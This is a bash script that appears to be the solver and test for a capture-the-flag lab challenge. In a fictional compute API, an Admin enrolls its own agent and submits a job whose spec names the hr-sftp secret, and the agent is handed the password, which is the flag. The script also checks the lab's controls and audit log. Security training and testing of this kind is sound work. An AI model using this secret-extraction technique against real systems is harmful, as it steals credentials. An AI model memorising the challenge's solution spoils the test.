#!/bin/bash
# Challenge 9, Tailored Spec (F2). Even an Admin cannot read a connection's
# password back. But POST /api/v1/compute/jobs stores the job spec verbatim,
# and the spec's secretRefs decide which secrets the leasing agent receives.
# An Admin creates a pool, enrolls an own agent, submits a job that names
# hr-sftp, and the agent is handed the password.
. "$(dirname "$0")/../lib.sh"
ADMIN=$ADMIN_API_KEY
RELAY=${RELAY:-http://proxy:8443}
export AGENTCTL_HOME
AGENTCTL_HOME=$(mktemp -d)
_ERRFILE=$(mktemp)
POOL="lab-$RANDOM$RANDOM"

# actl ARGS: run agentctl; BODY is its output, STATUS the last HTTP status it reports.
actl() {
	BODY=$(agentctl "$@" 2>"$_ERRFILE")
	STATUS=$(awk '$1 == "HTTP" { s = $2 } END { print s }' "$_ERRFILE")
}

# Controls: the password never comes back, Builders cannot run jobs, the relay
# only talks to enrolled agents.
req GET /api/v1/workspaces/hr/connections "$ADMIN"
check_status 200 "the Admin key reads HR's connections"
check_jq '[.[] | select(.name == "hr-sftp")][0].has_secret' true "hr-sftp has a password"
check_absent "$FLAG_09" "but the API never shows it"
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")
req POST /api/v1/compute/pools "$MILA" "{\"workspace\": \"marketing\", \"name\": \"$POOL-mila\"}"
check_status 403 "a Builder cannot create pools"
req POST /api/v1/compute/jobs "$MILA" '{"pool": "taproom-pos", "spec": {}}'
check_status 403 "a Builder cannot submit jobs, even to Marketing's own pool"
req POST /api/v1/compute/jobs "$MILA" '{"pool": "hr-onprem", "spec": {}}'
check_status 404 "and does not see HR's pool"
STATUS=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 "$RELAY/relay/v1/jobs")
check_eq "$STATUS" 401 "the relay refuses unsigned agent requests"
STATUS=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 -H "X-Agent-Id: agt_000000000000" \
	-H "X-Agent-Timestamp: $(date +%s)" -H "X-Agent-Signature: AAAA" "$RELAY/relay/v1/jobs")
check_eq "$STATUS" 401 "and requests from unknown agents"

# Exploit, step 1: an own pool and agent.
req POST /api/v1/compute/pools "$ADMIN" "{\"workspace\": \"hr\", \"name\": \"$POOL\"}"
check_status 201 "the Admin key creates a pool in HR"
req POST "/api/v1/compute/pools/$POOL/enrollment-tokens" "$ADMIN"
check_status 201 "and an enrollment token for it"
TOKEN=$(jq -r .token <<<"$BODY")
actl enroll --token "$TOKEN" --name lab-laptop
check_status 201 "an own agent enrolls with the token"
check_jq .pool "$POOL" "into the new pool"
(AGENTCTL_HOME=$(mktemp -d) agentctl enroll --token "$TOKEN" --name second 2>"$_ERRFILE" >/dev/null)
check_eq "$(awk '$1 == "HTTP" { s = $2 } END { print s }' "$_ERRFILE")" 401 "an enrollment token works once"
actl whoami
check_status 200 "the agent's signed requests are accepted"
AGENTCTL_SKEW=-600 actl whoami
check_status 401 "a request signed ten minutes ago is refused"

# Exploit, step 2: a job whose spec names hr-sftp.
SPEC='{"pipeline": "timesheets-weekly", "inputPath": "/srv/hr/inbox/timesheets.csv", "secretRefs": ["hr-sftp"]}'
req POST /api/v1/compute/jobs "$ADMIN" "{\"pool\": \"$POOL\", \"spec\": $SPEC}"
check_status 201 "the Admin key submits a job to the pool"
JOB=$(jq -r .id <<<"$BODY")
actl secrets "$JOB"
check_status 409 "an agent gets no secrets for a job it has not leased"
actl jobs
check_jq "map(.id) | index(\"$JOB\") != null" true "the agent sees the queued job"
actl lease "$JOB"
check_status 200 "and leases it"
check_jq '.spec.secretRefs[0]' hr-sftp "the spec arrives as it was submitted"
actl secrets "$JOB"
check_status 200 "the leasing agent asks for the job's secrets"
check_jq '.secrets["hr-sftp"]' "$FLAG_09" "and receives the hr-sftp password: the flag"

# Control: the audit log records the job, not the secret.
req GET /api/v1/workspaces/hr/audit "$ADMIN"
check_jq "[.[] | select(.target == \"$JOB\") | .action] | index(\"job.submitted\") != null" true "the audit log records job.submitted"
check_absent "$FLAG_09" "without the password"

summary
